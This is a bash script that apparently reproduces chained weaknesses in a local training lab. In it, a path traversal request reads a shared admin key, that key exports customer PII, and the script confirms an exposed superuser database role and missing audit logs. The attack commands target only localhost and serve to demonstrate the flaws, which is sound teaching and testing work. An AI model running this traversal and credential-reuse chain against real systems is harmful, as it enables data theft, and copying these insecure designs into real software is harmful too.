#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21180}"
DB_PORT="${LAB_DB_PORT:-21181}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-env-isolation-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() { echo "FAIL: $*" >&2; exit 1; }

echo "=== [0] Waiting for service readiness (${BASE_URL}/shop/ready, /blog/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  shop_resp="$(curl -fsS -m 2 "${BASE_URL}/shop/ready" 2>/dev/null || true)"
  blog_resp="$(curl -fsS -m 2 "${BASE_URL}/blog/ready" 2>/dev/null || true)"
  if printf '%s\n%s\n' "$shop_resp" "$blog_resp" | python3 "scripts/_lib.py" ready "$SERVICE_ID" 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || fail "${SERVICE_ID} did not become ready on ${BASE_URL} (another service may hold this port)"

echo "=== [1] Layer 1 (no environment isolation): blog theme reader can read the shop's shared admin config ==="
# テーマ読み込みに検査が無いため、ブログ側から同じ環境にあるショップの管理設定ファイルが読める
code="$(curl -sS -o "$TMP_DIR/leak.txt" -w '%{http_code}' -m 5 "${BASE_URL}/blog/theme?file=../config/system_admin.env" || echo curl_error)"
[[ "$code" == "200" ]] || fail "expected 200 from blog theme traversal, got ${code}"
admin_key="$(python3 "scripts/_lib.py" env_value "$TMP_DIR/leak.txt" LAB_ADMIN_API_KEY)"
[[ -n "$admin_key" && "$admin_key" != "NONE" ]] || fail "could not read LAB_ADMIN_API_KEY from blog-side traversal"
echo "REPRODUCED Layer 1: blog theme endpoint leaked the shared admin key '${admin_key}'."

echo "=== [2] Layer 2 (shared high-privilege credential): the leaked admin key exports all customer PII ==="
code="$(curl -sS -o "$TMP_DIR/customers.json" -w '%{http_code}' -m 5 -H "X-Lab-Admin-Key: ${admin_key}" "${BASE_URL}/shop/admin/api/customers/export" || echo curl_error)"
[[ "$code" == "200" ]] || fail "expected 200 from customer export with leaked key, got ${code}"
python3 "scripts/_lib.py" check_customers "$TMP_DIR/customers.json" || fail "customer export did not return the expected 4 PII records"
echo "REPRODUCED Layer 2: the key read from the blog side exported all 4 customer records (name/address/phone)."

echo "=== [3] Layer 3 (over-privileged DB role on a host-exposed port): superuser reaches everything ==="
# DB ポートがホストに直接出ている（接続できてしまう）
python3 "scripts/_lib.py" tcp_open "127.0.0.1" "$DB_PORT" || fail "expected DB port ${DB_PORT} to be reachable from host on vulnerable main"
# アプリが使う資格情報 lab_sysadmin はスーパーユーザー
is_super="$(docker compose exec -T db psql -U postgres -d lab_store -t -A -c "SELECT usesuper FROM pg_user WHERE usename='lab_sysadmin';")"
[[ "$is_super" == "t" ]] || fail "expected lab_sysadmin to be SUPERUSER on vulnerable main, got '${is_super}'"
echo "REPRODUCED Layer 3: DB port ${DB_PORT} is reachable from host and lab_sysadmin is SUPERUSER."

echo "=== [4] Layer 4 (no monitoring): the admin export left no audit record and raised no alert ==="
audit_count="$(docker compose exec -T db psql -U postgres -d lab_store -t -A -c "SELECT count(*) FROM lab_admin_audit;")"
alert_count="$(docker compose exec -T db psql -U postgres -d lab_store -t -A -c "SELECT count(*) FROM lab_security_alerts;")"
[[ "$audit_count" == "0" ]] || fail "expected 0 audit rows on vulnerable main, got ${audit_count}"
[[ "$alert_count" == "0" ]] || fail "expected 0 security alerts on vulnerable main, got ${alert_count}"
echo "REPRODUCED Layer 4: admin export recorded 0 audit rows and 0 alerts."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
